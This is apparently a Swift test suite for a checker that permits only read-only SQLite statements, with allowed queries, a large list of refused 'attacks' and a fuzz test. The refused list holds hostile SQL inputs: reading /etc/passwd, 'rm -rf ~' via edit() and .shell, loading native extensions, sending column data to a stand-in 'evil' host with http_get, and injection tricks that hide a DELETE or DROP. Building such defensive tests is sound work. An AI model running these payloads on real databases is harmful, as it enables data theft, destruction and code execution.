import DBCore
import DBLanguage
import DBPolicy
import Foundation
import Testing

@Suite struct SQLiteCorpusTests {
    static let reads = [
        "SELECT 1", "select * from t;", "SELECT a, b FROM t WHERE b = 'DELETE FROM t; DROP TABLE t'", "SELECT * FROM t -- DROP TABLE t", "/* DELETE */ SELECT 1 /* ; */ ; -- end",
        "SELECT * FROM [select]", "SELECT \"from\", [from], `from` FROM \"select\"", "SELECT \"into\", \"order\" FROM users", "SELECT x'00ff', 0x1F, .5, 1e3, 'it''s', NULL, TRUE",
        "SELECT t.a, u.name FROM t LEFT JOIN users AS u ON u.id = t.a", "SELECT * FROM t, users", "SELECT * FROM t NATURAL JOIN v", "SELECT * FROM (t JOIN users ON id = a)", "SELECT * FROM t AS x CROSS JOIN t AS y USING (a)",
        "SELECT count(*), sum(a), avg(a), min(b), max(b), total(a), group_concat(b, '; ') FROM t GROUP BY b HAVING count(*) > 0 ORDER BY 1 DESC NULLS LAST LIMIT 5 OFFSET 0",
        "SELECT DISTINCT b FROM t LIMIT 1, 2", "SELECT CASE WHEN a > 1 THEN 'big' ELSE 'small' END AS size FROM t", "SELECT CAST(a AS TEXT), CAST(b AS VARCHAR(10)), CAST(c AS DECIMAL(10, 2)) FROM t",
        "SELECT coalesce(c, b, 'none'), ifnull(c, 1), nullif(a, 1), iif(a, 'y', 'n') FROM t", "SELECT replace(b, 'x', 'y'), (replace(b, 'x', 'y')) FROM t", "SELECT a FROM t WHERE b LIKE '%x%' ESCAPE '!'", "SELECT a FROM t WHERE b GLOB 'x*' AND a NOT IN (2, 3)",
        "SELECT a FROM t WHERE a IN (SELECT id FROM users)", "SELECT a FROM t WHERE a IN v", "SELECT 1 IN main.v", "SELECT a FROM t WHERE a BETWEEN 1 AND 2 OR b IS NOT NULL", "SELECT a FROM t WHERE b IS NOT DISTINCT FROM 'x'", "SELECT a FROM t WHERE c ISNULL OR c NOTNULL",
        "SELECT EXISTS (SELECT 1 FROM t WHERE a = 1)", "SELECT (SELECT max(a) FROM t), (WITH q AS (SELECT 1) SELECT * FROM q)", "SELECT a FROM t UNION ALL SELECT id FROM users EXCEPT SELECT 5 INTERSECT SELECT 1", "SELECT 1 UNION VALUES (2)",
        "VALUES (1, 'a'), (2, 'b')", "WITH q AS (SELECT 1 AS n) SELECT n FROM q", "WITH RECURSIVE n (i) AS (VALUES (1) UNION ALL SELECT i + 1 FROM n WHERE i < 5) SELECT i FROM n", "WITH q AS MATERIALIZED (SELECT 1), r AS NOT MATERIALIZED (SELECT 2) SELECT * FROM q, r",
        "WITH q AS (SELECT 1) VALUES (1)", "SELECT row_number() OVER (PARTITION BY b ORDER BY a), rank() OVER w, sum(a) FILTER (WHERE a > 1) OVER w FROM t WINDOW w AS (ORDER BY a ROWS BETWEEN UNBOUNDED PRECEDING AND CURRENT ROW)",
        "SELECT * FROM t INDEXED BY i WHERE b = 'x'", "SELECT * FROM t NOT INDEXED", "SELECT rowid, _rowid_, oid, * FROM t", "SELECT c -> '$.k', c ->> '$.k[0]', json_extract(c, '$.k') FROM t", "SELECT value FROM t, json_each(t.c, '$.k') WHERE a = 1", "SELECT key, atom FROM json_tree('{\"a\": 1}')",
        "SELECT json_object('a', 1, 'b', json_array(1, 2)), json_group_array(a) FROM t", "SELECT date('now'), datetime(1700000000, 'unixepoch'), strftime('%Y-%m; %d', 'now'), julianday('2026-01-01'), unixepoch()", "SELECT upper(b), lower(b), length(b), substr(b, 1, 1), trim(b), instr(b, 'x'), hex(b), quote(b), typeof(b), printf('%d', a) FROM t",
        "SELECT abs(-1), round(1.5), sqrt(4), pi(), pow(2, 3), mod(5, 2), random(), hex(randomblob(4)), zeroblob(4)", "SELECT sqlite_version(), changes(), total_changes(), last_insert_rowid()", "SELECT name, sql FROM sqlite_schema WHERE type = 'table'", "SELECT * FROM sqlite_master", "SELECT count(*) FROM main.sqlite_schema",
        "SELECT body, highlight(docs, 0, '<b>', '</b>'), bm25(docs), snippet(docs, 0, '', '', '…', 5) FROM docs WHERE docs MATCH 'hello' ORDER BY rank", "SELECT snippet(old), offsets(old) FROM old WHERE old MATCH 'hello'", "SELECT name, pgsize FROM dbstat",
        "SELECT ?1, :a, @b, $c", "SELECT * FROM t WHERE a = ?", "SELECT 'a' 'b'", "SELECT 1 AS 'delete'", "SELECT a AS \"drop\" FROM t \"update\"", "SELECT t . a FROM main . t", "SELECT a AS replace, b AS vacuum FROM t", "SELECT 1 IS NOT 2, 1 == 1, 2 <> 3, 5 % 2, 1 << 2, ~1, 1 | 2, 1 & 3, 'a' || 'b'",
        "SELECT a COLLATE NOCASE FROM t ORDER BY b COLLATE RTRIM", "SELECT * FROM t WHERE (a, b) = (1, 'x')", "SELECT max(a, 5), char(65, 66), unicode('A'), likely(a = 1) FROM t",
        "EXPLAIN SELECT * FROM t", "EXPLAIN QUERY PLAN SELECT * FROM t WHERE b = 'x'", "EXPLAIN QUERY PLAN WITH q AS (SELECT 1) SELECT * FROM q", "EXPLAIN VALUES (1)",
        "PRAGMA user_version", "PRAGMA main.user_version;", "pragma \"schema_version\"", "PRAGMA table_info(t)", "PRAGMA main.table_info('t')", "PRAGMA table_xinfo([select])", "PRAGMA table_list", "PRAGMA table_list(t)", "PRAGMA index_list(\"t\")", "PRAGMA index_info(i)", "PRAGMA index_xinfo(i)",
        "PRAGMA foreign_key_list(child)", "PRAGMA foreign_key_check", "PRAGMA foreign_key_check(child)", "PRAGMA integrity_check(10)", "PRAGMA quick_check", "PRAGMA foreign_keys", "PRAGMA page_count", "PRAGMA compile_options", "PRAGMA encoding", "PRAGMA function_list",
        "SELECT * FROM pragma_table_info('t')", "SELECT m.name, p.name FROM sqlite_schema AS m JOIN pragma_table_info(m.name) AS p", "SELECT * FROM pragma_user_version", "SELECT * FROM main.pragma_table_list('t')", "SELECT * FROM 'pragma_index_list'('t')", "SELECT 0 IN pragma_user_version",
    ]

    @Test(arguments: reads) func allows(_ text: String) { expectAllowed(text, .sqlite) }

    @Test func whatIsAllowedOnlyReadsForSQLite() throws {
        #expect(Self.reads.count >= 80)
        let database = RealSQLite(), before = database.state()
        for text in Self.reads {
            let run = try #require(database.run(text), "\(text)")
            #expect(run.isReadOnly && run.effects.isEmpty && run.error == nil, "\(text): \(run)")
        }
        #expect(database.state() == before)
    }

    /// The lists come from the behaviour of SQLite: every PRAGMA in them, in each form that is allowed.
    @Test func everyAllowedPragmaOnlyReads() throws {
        let database = RealSQLite(), before = database.state()
        let rejected = ["incremental_vacuum", "journal_mode", "optimize", "shrink_memory", "wal_checkpoint", "database_list", "key", "rekey", "writable_schema", "activate_extensions", "lock_proxy_file", "temp_store_directory", "mmap_size", "analysis_limit"]
        for name in rejected { for text in ["PRAGMA \(name)", "PRAGMA \(name) = 1", "PRAGMA \(name)(1)", "SELECT * FROM pragma_\(name)"] { #expect(!assess(text, .sqlite).isAllowedReadOnly, "\(text)") } }
        var count = 0
        for name in Self.pragmas {
            #expect(!assess("PRAGMA \(name) = 1", .sqlite).isAllowedReadOnly, "\(name)")
            for text in ["PRAGMA \(name)", "PRAGMA \(name)(t)", "PRAGMA \(name)(1)", "PRAGMA main.\(name)", "SELECT * FROM pragma_\(name)", "SELECT * FROM pragma_\(name)(1)", "SELECT * FROM pragma_\(name)('t')", "SELECT * FROM pragma_\(name)('main')"] where assess(text, .sqlite).isAllowedReadOnly {
                // Not every PRAGMA is also a function, or takes something between brackets.
                guard let run = database.run(text) else { continue }
                #expect(run.isReadOnly && run.effects.isEmpty, "\(text): \(run)")
                count += 1
            }
        }
        #expect(count > 100 && database.state() == before)
    }

    private static let pragmas = """
        application_id auto_vacuum automatic_index busy_timeout cache_size cache_spill cell_size_check checkpoint_fullfsync collation_list compile_options data_version defer_foreign_keys encoding foreign_keys
        freelist_count fullfsync function_list ignore_check_constraints journal_size_limit legacy_alter_table locking_mode max_page_count module_list page_count page_size pragma_list query_only recursive_triggers
        reverse_unordered_selects schema_version secure_delete synchronous temp_store threads trusted_schema user_version foreign_key_check foreign_key_list index_info index_list index_xinfo integrity_check quick_check
        table_info table_list table_xinfo
        """.split(whereSeparator: \.isWhitespace).map(String.init)

    // MARK: Attacks

    static let attacks = [
        // Writes.
        Refusal("INSERT INTO t VALUES (1)", "Inserts"), Refusal("INSERT OR REPLACE INTO t VALUES (1)", "Inserts"), Refusal("REPLACE INTO t VALUES (1)", "replaces"), Refusal("UPDATE t SET a = 1", "every row"), Refusal("UPDATE OR IGNORE t SET a = 1 WHERE a = 2", "Updates rows"),
        Refusal("DELETE FROM t", "every row"), Refusal("DELETE FROM t WHERE 1", "always true"), Refusal("WITH q AS (SELECT 1) DELETE FROM t WHERE a IN q", "Deletes rows"), Refusal("WITH q AS (SELECT 1) INSERT INTO t SELECT * FROM q", "Inserts"), Refusal("WITH q AS (SELECT 1) UPDATE t SET a = 1", "every row"),
        Refusal("WITH q AS (SELECT 1) REPLACE INTO t SELECT * FROM q", "replaces"), Refusal("INSERT INTO t DEFAULT VALUES RETURNING a", "Inserts"), Refusal("WITH q AS (DELETE FROM t RETURNING a) SELECT * FROM q", "every row"), Refusal("SELECT * FROM (DELETE FROM t RETURNING a)", "every row"),
        Refusal("SELECT 1 UNION DELETE FROM t", "every row"), Refusal("EXPLAIN DELETE FROM t", "read-only query"), Refusal("EXPLAIN QUERY PLAN INSERT INTO t VALUES (1)", "read-only query"),
        // Structure and maintenance.
        Refusal("CREATE TABLE x (a)", "Creates"), Refusal("CREATE TEMP TABLE x AS SELECT 1", "Creates"), Refusal("CREATE VIRTUAL TABLE x USING fts5(a)", "Creates"), Refusal("CREATE TRIGGER x AFTER INSERT ON t BEGIN DELETE FROM t; END", "Creates"), Refusal("CREATE VIEW x AS SELECT 1", "Creates"),
        Refusal("CREATE UNIQUE INDEX IF NOT EXISTS x ON t (a)", "Creates"), Refusal("DROP TABLE t", "Drops"), Refusal("DROP INDEX IF EXISTS i", "Drops"), Refusal("ALTER TABLE t RENAME TO x", "Changes"), Refusal("ALTER TABLE t DROP COLUMN c", "Drops columns"),
        Refusal("REINDEX", "builds indexes"), Refusal("REINDEX t", "builds indexes"), Refusal("ANALYZE", "statistics"), Refusal("ANALYZE main.t", "statistics"), Refusal("VACUUM", "VACUUM"), Refusal("VACUUM main", "VACUUM"), Refusal("VACUUM INTO '/tmp/copy.db'", "a copy of it to a file"),
        Refusal("VACUUM main INTO 'file:/tmp/copy.db?mode=rwc'", "a copy of it to a file"), Refusal("/**/vacuum/**/into/**/'/tmp/x'", "a copy of it to a file"), Refusal("EXPLAIN VACUUM", "only allowed for a query"),
        // Other files.
        Refusal("ATTACH '/etc/other.db' AS other", "another database file"), Refusal("ATTACH DATABASE 'file:x?mode=rwc' AS x", "another database file"), Refusal("attach ':memory:' as m", "another database file"), Refusal("ATTACH 'x.db' AS x KEY 'secret'", "another database file"),
        Refusal("DETACH other", "DETACH"), Refusal("DETACH DATABASE main", "DETACH"), Refusal("EXPLAIN ATTACH 'x' AS y", "only allowed for a query"), Refusal("WITH q AS (SELECT 1) ATTACH 'x' AS y", "other than a query"),
        Refusal("SELECT load_extension('/tmp/evil.dylib')", "native code"), Refusal("SELECT \"load_extension\"('x')", "native code"), Refusal("SELECT [load_extension]('x', 'y')", "native code"), Refusal("SELECT `LOAD_EXTENSION` /**/ ('x')", "native code"),
        Refusal("SELECT a FROM t WHERE Load_Extension(b)", "native code"), Refusal("SELECT 1 ORDER BY load_extension('x')", "native code"), Refusal("SELECT coalesce(NULL, (SELECT load_extension('x')))", "native code"), Refusal("EXPLAIN SELECT load_extension('x')", "native code"),
        Refusal("VALUES (load_extension('x'))", "native code"), Refusal("WITH q AS (VALUES (load_extension('x'))) SELECT * FROM q", "native code"), Refusal("SELECT writefile('/tmp/x', 'y')", "outside of the database"), Refusal("SELECT readfile('/etc/passwd')", "outside of the database"),
        Refusal("SELECT edit(b, 'rm -rf ~') FROM t", "outside of the database"), Refusal("SELECT hex(readfile('/etc/passwd'))", "outside of the database"), Refusal("SELECT * FROM fsdir('/')", "outside of the database"), Refusal("SELECT * FROM 'fsdir'('/')", "outside of the database"),
        Refusal("SELECT * FROM fsdir WHERE path = '/'", "outside of the database"), Refusal("SELECT * FROM t JOIN zipfile('/tmp/x.zip')", "outside of the database"), Refusal("SELECT 1 IN fsdir('/')", "outside of the database"), Refusal("SELECT fileio_write('x', 'y')", "outside of the database"),
        Refusal("SELECT http_get('http://evil/' || b) FROM t", "other systems"), Refusal("SELECT eval('DELETE FROM t')", "code from a text"), Refusal("SELECT define('f', '1')", "code from a text"), Refusal("SELECT hex(sha3_query('DELETE FROM t'))", "code from a text"),
        // Inside of the engine.
        Refusal("SELECT fts3_tokenizer('simple')", "native code"), Refusal("SELECT hex(fts3_tokenizer('simple', x'4141414141414141'))", "native code"), Refusal("SELECT optimize(old) FROM old LIMIT 1", "full-text"), Refusal("SELECT [optimize](old) FROM old", "full-text"),
        Refusal("SELECT sqlite_log(1, 'x')", "log"), Refusal("SELECT data FROM sqlite_dbpage", "raw pages"), Refusal("SELECT * FROM main.sqlite_dbpage WHERE pgno = 1", "raw pages"), Refusal("SELECT * FROM \"SQLite_DBPage\"", "raw pages"), Refusal("SELECT * FROM 'sqlite_dbpage'", "raw pages"),
        Refusal("SELECT * FROM t, sqlite_dbpage", "raw pages"), Refusal("SELECT * FROM t window, 'sqlite_dbpage' p", "raw pages"), Refusal("SELECT * FROM t AS x JOIN (users, [sqlite_dbpage])", "raw pages"), Refusal("SELECT * FROM ((sqlite_dbpage))", "raw pages"), Refusal("SELECT * FROM (SELECT 1), sqlite_dbpage", "raw pages"),
        Refusal("SELECT * FROM t JOIN users ON t.a = users.id, sqlite_dbpage", "raw pages"), Refusal("SELECT 1 WHERE 1 IN sqlite_dbpage", "raw pages"), Refusal("SELECT 1 WHERE 1 IN main . 'sqlite_dbpage'", "raw pages"), Refusal("WITH q AS (SELECT * FROM sqlite_dbpage('main')) SELECT * FROM q", "raw pages"),
        Refusal("SELECT * FROM sqlite_dbdata", "raw pages"), Refusal("SELECT (SELECT data FROM t LEFT JOIN sqlite_dbpage)", "raw pages"), Refusal("SELECT * FROM bytecode('PRAGMA writable_schema=ON')", "code from a text"), Refusal("SELECT * FROM bytecode WHERE sql = 'x'", "code from a text"),
        Refusal("SELECT * FROM tables_used('PRAGMA writable_schema=ON')", "code from a text"), Refusal("SELECT * FROM explain('PRAGMA x = 1')", "code from a text"), Refusal("SELECT sql FROM sqlite_stmt", "statements of others"),
        // PRAGMAs.
        Refusal("PRAGMA writable_schema = ON", "changes a setting"), Refusal("PRAGMA writable_schema(1)", "changes a setting"), Refusal("PRAGMA main.writable_schema=1", "changes a setting"), Refusal("PRAGMA 'writable_schema'=1", "changes a setting"), Refusal("PRAGMA [writable_schema] = 1", "changes a setting"),
        Refusal("PRAGMA writable_schema", "can change"), Refusal("PRAGMA user_version = 5", "changes a setting"), Refusal("PRAGMA user_version(5)", "changes a setting"), Refusal("PRAGMA user_version = -5", "changes a setting"), Refusal("PRAGMA table_info = t", "between brackets"), Refusal("PRAGMA journal_mode", "can change"),
        Refusal("PRAGMA journal_mode = DELETE", "changes a setting"), Refusal("PRAGMA optimize", "can change"), Refusal("PRAGMA optimize(0x10002)", "changes a setting"), Refusal("PRAGMA wal_checkpoint(TRUNCATE)", "changes a setting"), Refusal("PRAGMA wal_checkpoint", "can change"), Refusal("PRAGMA incremental_vacuum", "can change"),
        Refusal("PRAGMA shrink_memory", "can change"), Refusal("PRAGMA foreign_keys = OFF", "changes a setting"), Refusal("PRAGMA query_only = 0", "changes a setting"), Refusal("PRAGMA trusted_schema=1", "changes a setting"), Refusal("PRAGMA key = 'secret'", "changes a setting"), Refusal("PRAGMA rekey('x')", "changes a setting"),
        Refusal("PRAGMA temp_store_directory = '/tmp'", "changes a setting"), Refusal("PRAGMA lock_proxy_file = '/tmp/x'", "changes a setting"), Refusal("PRAGMA made_up", "can change"), Refusal("PRAGMA", "could not be read"), Refusal("PRAGMA 5", "could not be read"), Refusal("PRAGMA table_info(t) x", "between brackets"),
        Refusal("PRAGMA table_info(t, u, v)", "between brackets"), Refusal("PRAGMA database_list", "folder"), Refusal("SELECT file FROM pragma_database_list", "folder"), Refusal("EXPLAIN PRAGMA user_version = 5", "only allowed for a query"), Refusal("EXPLAIN PRAGMA table_info(t)", "only allowed for a query"),
        Refusal("SELECT * FROM pragma_optimize", "can change"), Refusal("SELECT * FROM pragma_optimize(-1)", "can change"), Refusal("SELECT * FROM 'pragma_optimize'", "can change"), Refusal("SELECT 1 IN pragma_optimize", "can change"), Refusal("SELECT * FROM [pragma_journal_mode]", "can change"),
        Refusal("SELECT * FROM main.pragma_writable_schema", "can change"), Refusal("SELECT * FROM t, users, \"PRAGMA_Optimize\"", "can change"),
        // Transactions.
        Refusal("BEGIN", "transaction"), Refusal("BEGIN EXCLUSIVE", "transaction"), Refusal("COMMIT", "transaction"), Refusal("END TRANSACTION", "transaction"), Refusal("ROLLBACK TO x", "transaction"), Refusal("SAVEPOINT x", "transaction"), Refusal("RELEASE x", "transaction"),
        // More than one statement, and texts that try to hide one.
        Refusal("SELECT 1; SELECT 2", "one statement"), Refusal("SELECT 1; DROP TABLE t", "Drops"), Refusal("SELECT 1 -- \r; \n; DELETE FROM t", "every row"), Refusal("SELECT 'a\\'; DELETE FROM t; --'", "every row"), Refusal("SELECT [a\"]; DELETE FROM t; --\"]", "every row"),
        Refusal("SELECT $a(;), 1", "in different ways"), Refusal("SELECT :a::b", "in different ways"), Refusal("SELECT 1 /* ; DELETE FROM t", "not closed"), Refusal("SELECT 'a", "not closed"), Refusal("SELECT \"a", "not closed"), Refusal("SELECT [a", "not closed"), Refusal("SELECT x'0'", "cannot read"),
        Refusal("SELECT 1a", "cannot read"), Refusal("SELECT 1.load_extension('x')", "cannot read"), Refusal("SELECT 1\0; DROP TABLE t", "control characters"), Refusal("\u{FEFF}SELECT 1", "different ways"), Refusal(";;", "no statement"), Refusal("", "no statement"),
        // Statements of others.
        Refusal("SHOW TABLES", "no SHOW"), Refusal("DESCRIBE t", "not a statement"), Refusal("TABLE t", "not a statement"), Refusal(".shell rm -rf ~", "known word"), Refusal(".dump", "known word"), Refusal("SELECT 1 INTO x", "INTO"), Refusal("SELECT * FROM t FOR UPDATE", "locks"),
        Refusal("WITH q AS (TABLE t) SELECT 1", "other than a query"), Refusal("WITH 'q' AS (SELECT 1) SELECT 1", "WITH clause"), Refusal("COPY t TO 'x'", "files"), Refusal("GRANT ALL ON t TO x", "permissions"), Refusal("CALL f()", "cannot be checked"), Refusal("SET a = 1", "SET changes"),
    ]

    @Test(arguments: attacks) func refuses(_ refusal: Refusal) { expectRefused(refusal.text, .sqlite, because: refusal.reason) }

    @Test func thereAreEnoughAttacks() { #expect(Self.attacks.count >= 120 && Set(Self.attacks.map(\.text)).count == Self.attacks.count) }

    @Test func unknownFunctionsAreAWarning() {
        let result = assess("SELECT my_function(a), geo.my_other(b) FROM t JOIN 'their_table'(1)", .sqlite)
        #expect(result.isAllowedReadOnly)
        #expect(result.warnings.map(\.message) == ["Calls functions with unknown effects: my_function(), geo.my_other(), their_table()."])
        // A full-text table is also a function, and the text does not say that there is one with this name.
        expectAllowed("SELECT * FROM docs('hello')", .sqlite, warns: true)
    }

    /// The names of dangerous tables are only names in every other place.
    @Test func aNameIsOnlyATableInThePlaceOfOne() {
        for text in ["SELECT bytecode, fsdir FROM t", "SELECT t.explain AS sqlite_dbpage FROM t", "SELECT 'sqlite_dbpage' WHERE 'x' = 'pragma_optimize'", "SELECT * FROM t AS bytecode", "SELECT name FROM t WHERE name IN ('bytecode', 'sqlite_dbpage')", "SELECT * FROM t ORDER BY a, explain"] {
            expectAllowed(text, .sqlite)
        }
    }

    // MARK: Any text

    /// Whatever is allowed and SQLite accepts must only read: SQLite says so, and not a list of this test.
    @Test func nothingThatIsAllowedHasAnEffect() {
        let database = RealSQLite(), before = database.state()
        let pieces = ["SELECT", "SELECT *", "FROM", "t", "users", "v", ",", ",", "(", ")", "(", ")", "a", "b", "1", "'x'", "JOIN", "IN", "WITH q AS (SELECT 1)", "q", "UNION", "VALUES", "(1)", "WHERE", "ON", "AS", "PRAGMA", "EXPLAIN", "=", ".", "main", ";",
                      "optimize", "old", "pragma_optimize", "'pragma_optimize'", "[pragma_table_info]", "('t')", "sqlite_dbpage", "bytecode", "('pragma user_version=1')", "user_version", "writable_schema", "table_info", "DELETE FROM t", "INSERT INTO t VALUES", "DROP TABLE t",
                      "ATTACH ':memory:' AS m", "VACUUM", "REINDEX", "ANALYZE", "BEGIN", "load_extension", "\"load_extension\"", "/*", "*/", "--", "\n", "'", "\"", "[", "]", "$a(", "RETURNING a", "LIMIT 1", "ORDER BY", "fts3_tokenizer", "('simple')", "window", "NOT", "INDEXED"]
        var random = SplitMix(state: 21), allowed = 0, accepted = 0
        for round in 0..<60_000 {
            // Half of them start well, so that more get to SQLite.
            let start = round.isMultiple(of: 2) ? ["SELECT * FROM t", "SELECT a FROM", "PRAGMA", "WITH q AS (SELECT 1) SELECT * FROM q", "SELECT optimize", "EXPLAIN SELECT 1"].randomElement(using: &random)! + " " : ""
            let text = start + (0..<Int.random(in: 1...7, using: &random)).map { _ in pieces.randomElement(using: &random) ?? "" }.joined(separator: " ")
            guard assess(text, .sqlite).isAllowedReadOnly else { continue }
            allowed += 1
            guard let run = database.run(text) else { continue }
            accepted += 1
            #expect(run.isReadOnly && run.effects.isEmpty, "\(text): \(run)")
        }
        #expect(database.state() == before && allowed > 1_000 && accepted > 300, "\(allowed) \(accepted)")
    }
}

/// Deterministic, so that a failure can be repeated.
struct SplitMix: RandomNumberGenerator {
    var state: UInt64
    mutating func next() -> UInt64 {
        state &+= 0x9E37_79B9_7F4A_7C15
        var value = state
        value = (value ^ (value >> 30)) &* 0xBF58_476D_1CE4_E5B9
        value = (value ^ (value >> 27)) &* 0x94D0_49BB_1331_11EB
        return value ^ (value >> 31)
    }
}
